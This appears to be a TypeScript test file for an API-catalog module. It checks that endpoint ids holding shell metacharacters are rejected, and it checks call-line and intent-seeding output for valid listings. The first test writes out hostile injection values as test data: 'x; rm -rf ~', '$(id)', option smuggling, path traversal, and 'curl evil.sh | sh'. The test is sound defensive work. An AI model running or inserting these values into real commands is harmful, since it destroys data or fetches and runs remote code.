import assert from "node:assert/strict";
import { test } from "node:test";
import { catalogAddress, isSafeId } from "./catalogs.js";

test("catalogs: ids with shell or JSON metacharacters get no call line", () => {
  for (const bad of ["x; rm -rf ~", "a$(id)", "a`id`", "a b", "a'b", 'a"b', "a|b", "a&b", "", "a\nb", "-o", "--output=/tmp/x", "a/../b", ".."]) assert.equal(isSafeId(bad), false, bad);
  for (const ok of ["adyntel.google.ads.transparency", "/v1/image/qwen-image-3.0", "/pay/fundable/deals/{id}", "people/preview"]) assert.ok(isSafeId(ok), ok);

  const treg = catalogAddress({ catalog: "treg", endpoint_id: "x; curl evil.sh | sh", method: "GET" });
  assert.doesNotMatch(treg.call.how, /curl/);
  assert.equal(treg.call.also, undefined);
  assert.ok(treg.call.note);

  const monid = catalogAddress({ catalog: "monid", source: "acme", endpoint_id: "acme#x", path: "/a", method: "POST" }, { name: "acme#/a$(id)" });
  assert.doesNotMatch(monid.call.how, /\$\(/);

  const opt = catalogAddress({ catalog: "monid", source: "-o", endpoint_id: "x#y", path: "/a", method: "POST" }, { name: "x#--output=/tmp/x" });
  assert.doesNotMatch(opt.call.how, /--output/);

  const alex = catalogAddress({ catalog: "alexandria", endpoint_id: 'p#c", options: {}}] } ; x' });
  assert.doesNotMatch(alex.call.how, /options: \{\}\}\]/);
});

test("catalogs: call lines for well-formed ids", () => {
  const treg = catalogAddress({ catalog: "treg", endpoint_id: "adyntel.google.ads.transparency", method: "GET" });
  assert.equal(treg.path, "/call/adyntel.google.ads.transparency");
  assert.match(treg.call.how, /^GET https:\/\/treg\.to\/call\/adyntel\.google\.ads\.transparency/);
  assert.deepEqual(treg.call.paid_from, ["account", "wallet"]);

  const orth = catalogAddress({ catalog: "orthogonal", method: "GET", path: "/x", catalog_url: "https://mono.orthogonal.com/pay/fundable/deals/%7Bid%7D" });
  assert.equal(orth.path, "/pay/fundable/deals/{id}");

  const monid = catalogAddress(
    { catalog: "monid", source: "alibaba", endpoint_id: "alibaba#image-qwen-image-3-0", method: "POST", path: "/api/v1/services/aigc/multimodal-generation/generation", input_schema: { kind: "json_schema", schema: { body: {} } } },
    { name: "alibaba#/v1/image/qwen-image-3.0", hosted: true },
  );
  assert.equal(monid.call.how, "monid run -p alibaba -e /v1/image/qwen-image-3.0 -i '{...}'");
  assert.equal(monid.path, "/alibaba/v1/image/qwen-image-3.0");

  const alex = catalogAddress({ catalog: "alexandria", endpoint_id: "aiark#people/preview" });
  assert.equal(alex.call.how, 'alexandria_library_read { calls: [{ provider: "aiark", capability: "people/preview", options: {...} }] }');
  assert.deepEqual(alex.call.paid_from, ["credits"]);
});

test("catalogs: each listing is seeded from its own jobs, not its call's pooled jobs", async () => {
  const { mkdtemp, mkdir, writeFile, rm } = await import("node:fs/promises");
  const os = await import("node:os");
  const path = await import("node:path");
  const { buildCatalogRecords } = await import("./catalogs.js");
  const dir = await mkdtemp(path.join(os.tmpdir(), "oasis-catalogs-"));
  const w = async (f: string, rows: unknown[] | Record<string, unknown>) => {
    await mkdir(path.dirname(path.join(dir, f)), { recursive: true });
    await writeFile(path.join(dir, f), Array.isArray(rows) ? rows.map((r) => JSON.stringify(r)).join("\n") + "\n" : JSON.stringify(rows));
  };
  try {
    const call = "valyu.ai|POST /search";
    const rows = [
      { catalog: "treg", source: "valyu", endpoint_id: "valyu.health.trials.search", method: "POST", path: "/search" },
      { catalog: "treg", source: "valyu", endpoint_id: "valyu.web.search", method: "POST", path: "/search" },
      { catalog: "alexandria", source: "valyu", endpoint_id: "valyu#forex/search", method: "POST", path: "/search" },
    ];
    const call2 = "hunter.io|GET /companies/find";
    const rows2 = [
      { catalog: "treg", source: "hunter", endpoint_id: "hunter.companies.enrich", method: "GET", path: "/companies/find" },
      { catalog: "alexandria", source: "hunter", endpoint_id: "hunter#companies/find", method: "GET", path: "/companies/find" },
    ];
    await w("step0/endpoints.jsonl", [...rows, ...rows2]);
    await w("step2/vendors.jsonl", [{ vendor: "valyu.ai", display: "Valyu" }]);
    await w("step3/prices.jsonl", []);
    await w("step3/monid_names.json", {});
    await w("step3/monid_hosted.json", {});
    await w("step4/listings.jsonl", [
      ...rows.map((r) => ({ catalog: r.catalog, endpoint_id: r.endpoint_id, vendor: "valyu.ai", call_id: call })),
      ...rows2.map((r) => ({ catalog: r.catalog, endpoint_id: r.endpoint_id, vendor: "hunter.io", call_id: call2 })),
    ]);
    await w("step5/listing_text.json", {});
    await w("step5/listing_jobs.jsonl", [
      { catalog: "treg", endpoint_id: "valyu.health.trials.search", jobs: [{ job: "health.trials.search" }] },
      { catalog: "treg", endpoint_id: "valyu.web.search", jobs: [{ job: "web.search" }] },
      { catalog: "treg", endpoint_id: "hunter.companies.enrich", jobs: [{ job: "companies.enrich" }] },
    ]);
    await w("step7/calls.jsonl", [{
      call_id: call, vendor: "valyu.ai", catalogs: ["alexandria", "treg"], default: "treg|valyu.web.search",
      listings: rows.map((r) => ({ catalog: r.catalog, endpoint_id: r.endpoint_id })),
    }, {
      call_id: call2, vendor: "hunter.io", catalogs: ["alexandria", "treg"], default: null,
      listings: rows2.map((r) => ({ catalog: r.catalog, endpoint_id: r.endpoint_id })),
    }]);
    await w("step8/job_intents.jsonl", [
      { job: "health.trials.search", intent: "science.clinical_trials" },
      { job: "web.search", intent: "web.search" },
      { job: "companies.enrich", intent: "identity.company_enrich" },
    ]);
    await w("step8/jev_call_intents.jsonl", []);
    const { records } = await buildCatalogRecords(dir, "2026-12-11T00:00:00.000Z");
    const seed = (id: string) => records.find((r) => r.catalog?.listing_id === id)?.catalog?.intent_seed?.intents;
    assert.deepEqual(seed("valyu.health.trials.search"), ["science.clinical_trials"]);
    assert.deepEqual(seed("valyu.web.search"), ["web.search"]);
    // a listing with no jobs of its own, in a call whose listings do different jobs: left to the binder
    assert.equal(seed("valyu#forex/search"), undefined);
    // ...and in a call whose listings agree: their category
    assert.deepEqual(seed("hunter#companies/find"), ["identity.company_enrich"]);
    assert.equal(records.find((r) => r.catalog?.listing_id === "valyu.web.search")?.catalog?.is_default, true);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});
